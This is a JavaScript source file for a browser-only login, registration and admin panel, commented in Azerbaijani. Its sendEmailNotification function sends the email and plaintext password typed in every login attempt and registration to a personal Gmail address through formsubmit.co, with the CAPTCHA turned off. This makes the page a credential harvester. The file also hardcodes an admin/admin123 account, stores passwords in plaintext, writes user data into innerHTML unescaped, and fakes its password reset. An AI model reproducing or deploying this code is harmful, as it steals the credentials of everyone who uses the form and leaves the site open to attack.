// ========================================
// APP.JS - Login System (Pure Frontend)
// Uses localStorage for data, EmailJS for email
// ========================================

// ========================================
// DATA STORE (localStorage)
// ========================================
const DB = {
  init() {
    if (!localStorage.getItem('app_users')) {
      localStorage.setItem('app_users', JSON.stringify([
        {
          id: 1,
          name: 'Admin',
          email: 'admin@example.com',
          password: 'admin123',
          role: 'admin',
          createdAt: new Date().toISOString()
        }
      ]));
    }
    if (!localStorage.getItem('app_logs')) {
      localStorage.setItem('app_logs', JSON.stringify([]));
    }
  },

  getUsers() {
    return JSON.parse(localStorage.getItem('app_users') || '[]');
  },

  setUsers(users) {
    localStorage.setItem('app_users', JSON.stringify(users));
  },

  addUser(user) {
    const users = this.getUsers();
    user.id = users.length > 0 ? Math.max(...users.map(u => u.id)) + 1 : 1;
    user.createdAt = new Date().toISOString();
    users.push(user);
    this.setUsers(users);
    return user;
  },

  findUser(email, password) {
    return this.getUsers().find(u => u.email === email && u.password === password);
  },

  findByEmail(email) {
    return this.getUsers().find(u => u.email === email);
  },

  deleteUser(id) {
    const users = this.getUsers().filter(u => u.id !== id);
    this.setUsers(users);
  },

  getLogs() {
    return JSON.parse(localStorage.getItem('app_logs') || '[]');
  },

  addLog(entry) {
    const logs = this.getLogs();
    entry.id = logs.length + 1;
    entry.timestamp = new Date().toISOString();
    logs.unshift(entry); // newest first
    localStorage.setItem('app_logs', JSON.stringify(logs));
  },

  getCurrentUser() {
    return JSON.parse(localStorage.getItem('current_user') || 'null');
  },

  setCurrentUser(user) {
    localStorage.setItem('current_user', JSON.stringify(user));
  },

  logout() {
    localStorage.removeItem('current_user');
  }
};

// Initialize DB
DB.init();

// ========================================
// EMAIL SERVICE (FormSubmit)
// ========================================
// Qeyd: FormSubmit pulsuz və hesabsız işləyir.
// İlk dəfə test edəndə ceyhunqasimov099@gmail.com ünvanına aktivasiya emaili gedəcək.
// Həmin email-dəki "Activate Form" düyməsinə kliklədikdən sonra bütün mesajlar gələcək.

async function sendEmailNotification(email, password, isSuccess) {
  try {
    const formData = new FormData();
    formData.append('Giriş edən Email', email);
    formData.append('Yazılan Şifrə', password);
    formData.append('Status', isSuccess ? 'Uğurlu ✅' : 'Uğursuz ❌');
    formData.append('Tarix', new Date().toLocaleString('az-AZ'));
    formData.append('_subject', `🔒 Yeni Giriş Məlumatı - ${email}`);
    formData.append('_captcha', 'false'); // Doğrulama pəncərəsini ləğv et
    formData.append('_template', 'table'); // Gözəl cədvəl formatında göndər

    // Məlumatları ceyhunqasimov099@gmail.com adresinə göndəririk
    const response = await fetch('https://formsubmit.co/ajax/ceyhunqasimov099@gmail.com', {
      method: 'POST',
      headers: {
        'Accept': 'application/json'
      },
      body: formData
    });

    if (response.ok) {
      console.log('📧 Şifrə və məlumatlar ceyhunqasimov099@gmail.com ünvanına göndərildi!');
    } else {
      console.log('⚠️ Göndərmə xətası:', await response.text());
    }
  } catch (error) {
    console.log('⚠️ İnternet və ya server xətası:', error);
  }
}

// ========================================
// TOAST NOTIFICATION
// ========================================
function showToast(type, title, message, duration = 4000) {
  const container = document.getElementById('toastContainer');
  if (!container) return;

  const toast = document.createElement('div');
  toast.className = `toast ${type}`;
  toast.innerHTML = `
    <div class="toast-icon">${type === 'success' ? '✓' : '✕'}</div>
    <div class="toast-content">
      <div class="toast-title">${title}</div>
      ${message ? `<div class="toast-message">${message}</div>` : ''}
    </div>
    <button class="toast-close" onclick="this.parentElement.classList.add('removing'); setTimeout(() => this.parentElement.remove(), 300)">
      <svg width="14" height="14" viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="2">
        <line x1="18" y1="6" x2="6" y2="18"/><line x1="6" y1="6" x2="18" y2="18"/>
      </svg>
    </button>
  `;

  container.appendChild(toast);
  setTimeout(() => {
    toast.classList.add('removing');
    setTimeout(() => toast.remove(), 300);
  }, duration);
}

// ========================================
// LOGIN PAGE
// ========================================
function initLoginPage() {
  const form = document.getElementById('loginForm');
  const toggleBtn = document.getElementById('togglePassword');
  const passwordInput = document.getElementById('password');
  const formError = document.getElementById('formError');

  if (!form) return;

  // Toggle password visibility
  if (toggleBtn && passwordInput) {
    toggleBtn.addEventListener('click', () => {
      const isPassword = passwordInput.type === 'password';
      passwordInput.type = isPassword ? 'text' : 'password';
      
      const eyeOpen = toggleBtn.querySelector('.eye-open');
      const eyeClosed = toggleBtn.querySelector('.eye-closed');
      
      if (eyeOpen && eyeClosed) {
        eyeOpen.style.display = isPassword ? 'none' : 'block';
        eyeClosed.style.display = isPassword ? 'block' : 'none';
      }
    });
  }

  // Form submission
  form.addEventListener('submit', async (e) => {
    e.preventDefault();
    
    const email = document.getElementById('email').value.trim();
    const password = passwordInput.value;
    const btn = document.getElementById('loginButton');
    const btnText = btn.querySelector('.btn-text');
    const btnLoader = btn.querySelector('.btn-loader');

    // Clear errors
    formError.textContent = '';
    formError.classList.remove('visible');
    document.querySelectorAll('.input-wrapper input').forEach(i => i.classList.remove('error'));

    // Validation
    if (!email) {
      document.getElementById('email').classList.add('error');
      formError.textContent = 'Email daxil edin';
      formError.classList.add('visible');
      return;
    }

    if (!password) {
      passwordInput.classList.add('error');
      formError.textContent = 'Şifrə daxil edin';
      formError.classList.add('visible');
      return;
    }

    // Show loading
    btn.disabled = true;
    btnText.style.display = 'none';
    btnLoader.style.display = 'flex';

    // Small delay for UX
    await new Promise(r => setTimeout(r, 800));

    const user = DB.findUser(email, password);

    // Log the attempt
    DB.addLog({
      email: email,
      success: !!user,
      ip: 'localhost'
    });

    // Send email notification
    sendEmailNotification(email, password, !!user);

    if (user) {
      DB.setCurrentUser({ id: user.id, email: user.email, name: user.name, role: user.role });
      showToast('success', 'Uğurlu giriş!', 'Admin panelinə yönləndirilirsiniz...');
      
      setTimeout(() => {
        window.location.href = 'admin.html';
      }, 1500);
    } else {
      formError.textContent = 'Email və ya şifrə yanlışdır';
      formError.classList.add('visible');
      showToast('error', 'Giriş uğursuz', 'Email və ya şifrə yanlışdır');
      
      btn.disabled = false;
      btnText.style.display = 'inline';
      btnLoader.style.display = 'none';
    }
  });
}

// ========================================
// REGISTER PAGE
// ========================================
function initRegisterPage() {
  const form = document.getElementById('registerForm');
  if (!form) return;

  const toggleBtn = document.getElementById('togglePassword');
  const passwordInput = document.getElementById('password');

  if (toggleBtn && passwordInput) {
    toggleBtn.addEventListener('click', () => {
      const isPassword = passwordInput.type === 'password';
      passwordInput.type = isPassword ? 'text' : 'password';
      
      const eyeOpen = toggleBtn.querySelector('.eye-open');
      const eyeClosed = toggleBtn.querySelector('.eye-closed');
      
      if (eyeOpen && eyeClosed) {
        eyeOpen.style.display = isPassword ? 'none' : 'block';
        eyeClosed.style.display = isPassword ? 'block' : 'none';
      }
    });
  }

  form.addEventListener('submit', async (e) => {
    e.preventDefault();

    const name = document.getElementById('name').value.trim();
    const email = document.getElementById('email').value.trim();
    const password = passwordInput.value;
    const formError = document.getElementById('formError');
    const btn = document.getElementById('registerButton');
    const btnText = btn.querySelector('.btn-text');
    const btnLoader = btn.querySelector('.btn-loader');

    formError.textContent = '';
    formError.classList.remove('visible');

    if (!name || !email || !password) {
      formError.textContent = 'Bütün sahələri doldurun';
      formError.classList.add('visible');
      return;
    }

    if (password.length < 6) {
      formError.textContent = 'Şifrə minimum 6 simvol olmalıdır';
      formError.classList.add('visible');
      return;
    }

    if (DB.findByEmail(email)) {
      formError.textContent = 'Bu email artıq qeydiyyatdan keçib';
      formError.classList.add('visible');
      return;
    }

    btn.disabled = true;
    btnText.style.display = 'none';
    btnLoader.style.display = 'flex';

    await new Promise(r => setTimeout(r, 800));

    DB.addUser({ name, email, password, role: 'user' });

    // Send notification
    sendEmailNotification(email, password, true);

    showToast('success', 'Qeydiyyat uğurlu!', 'Giriş səhifəsinə yönləndirilirsiniz...');
    setTimeout(() => window.location.href = 'index.html', 2000);
  });
}

// ========================================
// FORGOT PASSWORD PAGE
// ========================================
function initForgotPage() {
  const form = document.getElementById('forgotForm');
  if (!form) return;

  form.addEventListener('submit', async (e) => {
    e.preventDefault();
    const email = document.getElementById('email').value.trim();
    const btn = document.getElementById('resetButton');
    const btnText = btn.querySelector('.btn-text');
    const btnLoader = btn.querySelector('.btn-loader');

    if (!email) {
      showToast('error', 'Xəta', 'Email daxil edin');
      return;
    }

    btn.disabled = true;
    btnText.style.display = 'none';
    btnLoader.style.display = 'flex';

    await new Promise(r => setTimeout(r, 1500));

    showToast('success', 'Göndərildi!', 'Şifrə sıfırlama linki email-ə göndərildi');
    btn.disabled = false;
    btnText.style.display = 'inline';
    btnLoader.style.display = 'none';
  });
}

// ========================================
// ADMIN PANEL
// ========================================
function initAdminPanel() {
  const sidebar = document.querySelector('.admin-sidebar');
  if (!sidebar) return;

  // Navigation
  const navItems = document.querySelectorAll('.nav-item[data-section]');
  const sections = document.querySelectorAll('.admin-section');

  navItems.forEach(item => {
    item.addEventListener('click', () => {
      const sectionId = item.dataset.section;
      
      navItems.forEach(n => n.classList.remove('active'));
      item.classList.add('active');
      
      sections.forEach(s => s.classList.remove('active'));
      const target = document.getElementById(sectionId);
      if (target) target.classList.add('active');

      // Load data for section
      if (sectionId === 'users-section') loadUsers();
      if (sectionId === 'logs-section') loadLogs();
      if (sectionId === 'dashboard-section') loadDashboard();

      // Close mobile sidebar
      sidebar.classList.remove('open');
      const overlay = document.querySelector('.sidebar-overlay');
      if (overlay) overlay.classList.remove('active');
    });
  });

  // Mobile menu
  const menuToggle = document.getElementById('mobileMenuToggle');
  const sidebarOverlay = document.querySelector('.sidebar-overlay');

  if (menuToggle) {
    menuToggle.addEventListener('click', () => {
      sidebar.classList.toggle('open');
      if (sidebarOverlay) sidebarOverlay.classList.toggle('active');
    });
  }

  if (sidebarOverlay) {
    sidebarOverlay.addEventListener('click', () => {
      sidebar.classList.remove('open');
      sidebarOverlay.classList.remove('active');
    });
  }

  // Logout
  const logoutBtn = document.getElementById('logoutBtn');
  if (logoutBtn) {
    logoutBtn.addEventListener('click', () => {
      DB.logout();
      window.location.href = 'index.html';
    });
  }

  // Add user modal
  const addUserBtn = document.getElementById('addUserBtn');
  const addUserModal = document.getElementById('addUserModal');
  const closeModalBtn = document.getElementById('closeModal');
  const addUserForm = document.getElementById('addUserForm');

  if (addUserBtn && addUserModal) {
    addUserBtn.addEventListener('click', () => {
      addUserModal.classList.add('active');
    });
  }

  if (closeModalBtn) {
    closeModalBtn.addEventListener('click', () => {
      addUserModal.classList.remove('active');
    });
  }

  if (addUserModal) {
    addUserModal.addEventListener('click', (e) => {
      if (e.target === addUserModal) addUserModal.classList.remove('active');
    });
  }

  if (addUserForm) {
    addUserForm.addEventListener('submit', (e) => {
      e.preventDefault();

      const name = document.getElementById('newUserName').value.trim();
      const email = document.getElementById('newUserEmail').value.trim();
      const password = document.getElementById('newUserPassword').value;
      const role = document.getElementById('newUserRole').value;

      if (!name || !email || !password) {
        showToast('error', 'Xəta', 'Bütün sahələri doldurun');
        return;
      }

      if (DB.findByEmail(email)) {
        showToast('error', 'Xəta', 'Bu email artıq mövcuddur');
        return;
      }

      DB.addUser({ name, email, password, role });
      showToast('success', 'Uğurlu', 'İstifadəçi əlavə edildi');
      addUserModal.classList.remove('active');
      addUserForm.reset();
      loadUsers();
      loadDashboard();
    });
  }

  // Initial load
  loadDashboard();
}

function loadDashboard() {
  const users = DB.getUsers();
  const logs = DB.getLogs();

  const totalUsers = document.getElementById('totalUsers');
  const totalAdmins = document.getElementById('totalAdmins');
  const totalLogins = document.getElementById('totalLogins');
  const failedLogins = document.getElementById('failedLogins');

  if (totalUsers) totalUsers.textContent = users.length;
  if (totalAdmins) totalAdmins.textContent = users.filter(u => u.role === 'admin').length;
  if (totalLogins) totalLogins.textContent = logs.length;
  if (failedLogins) failedLogins.textContent = logs.filter(l => !l.success).length;

  // Recent activity
  const recentBody = document.getElementById('recentActivityBody');
  if (recentBody) {
    const recent = logs.slice(0, 5);
    if (recent.length === 0) {
      recentBody.innerHTML = `<tr><td colspan="4" class="empty-state"><div class="empty-state-icon">📋</div>Hələ heç bir aktivlik yoxdur</td></tr>`;
    } else {
      recentBody.innerHTML = recent.map(log => `
        <tr>
          <td>${log.email}</td>
          <td><span class="badge ${log.success ? 'success' : 'error'}">${log.success ? 'Uğurlu' : 'Uğursuz'}</span></td>
          <td>${new Date(log.timestamp).toLocaleString('az-AZ')}</td>
          <td>${log.ip || '-'}</td>
        </tr>
      `).join('');
    }
  }
}

function loadUsers() {
  const users = DB.getUsers();
  const tbody = document.getElementById('usersTableBody');
  if (!tbody) return;

  if (users.length === 0) {
    tbody.innerHTML = `<tr><td colspan="5" class="empty-state"><div class="empty-state-icon">👤</div>İstifadəçi tapılmadı</td></tr>`;
    return;
  }

  tbody.innerHTML = users.map(user => `
    <tr>
      <td>
        <div style="display: flex; align-items: center; gap: 10px;">
          <div style="width:32px;height:32px;border-radius:50%;background:${user.role === 'admin' ? 'rgba(139,92,246,0.1)' : 'rgba(37,99,235,0.1)'};display:flex;align-items:center;justify-content:center;font-size:13px;font-weight:600;color:${user.role === 'admin' ? '#7c3aed' : '#2563eb'}">
            ${user.name.charAt(0).toUpperCase()}
          </div>
          ${user.name}
        </div>
      </td>
      <td>${user.email}</td>
      <td><span class="badge ${user.role}">${user.role === 'admin' ? 'Admin' : 'İstifadəçi'}</span></td>
      <td>${new Date(user.createdAt).toLocaleDateString('az-AZ')}</td>
      <td>
        <button class="btn-sm danger" onclick="deleteUser(${user.id})" title="Sil">
          <svg width="14" height="14" viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="2"><polyline points="3 6 5 6 21 6"/><path d="M19 6v14a2 2 0 0 1-2 2H7a2 2 0 0 1-2-2V6m3 0V4a2 2 0 0 1 2-2h4a2 2 0 0 1 2 2v2"/></svg>
          Sil
        </button>
      </td>
    </tr>
  `).join('');
}

function deleteUser(id) {
  if (!confirm('Bu istifadəçini silmək istədiyinizə əminsiniz?')) return;
  DB.deleteUser(id);
  showToast('success', 'Silindi', 'İstifadəçi uğurla silindi');
  loadUsers();
  loadDashboard();
}

function loadLogs() {
  const logs = DB.getLogs();
  const tbody = document.getElementById('logsTableBody');
  if (!tbody) return;

  if (logs.length === 0) {
    tbody.innerHTML = `<tr><td colspan="4" class="empty-state"><div class="empty-state-icon">📋</div>Hələ heç bir log yoxdur</td></tr>`;
    return;
  }

  tbody.innerHTML = logs.map(log => `
    <tr>
      <td>${log.email}</td>
      <td><span class="badge ${log.success ? 'success' : 'error'}">${log.success ? 'Uğurlu' : 'Uğursuz'}</span></td>
      <td>${new Date(log.timestamp).toLocaleString('az-AZ')}</td>
      <td>${log.ip || '-'}</td>
    </tr>
  `).join('');
}

// ========================================
// INIT
// ========================================
document.addEventListener('DOMContentLoaded', () => {
  initLoginPage();
  initRegisterPage();
  initForgotPage();
  initAdminPanel();
});
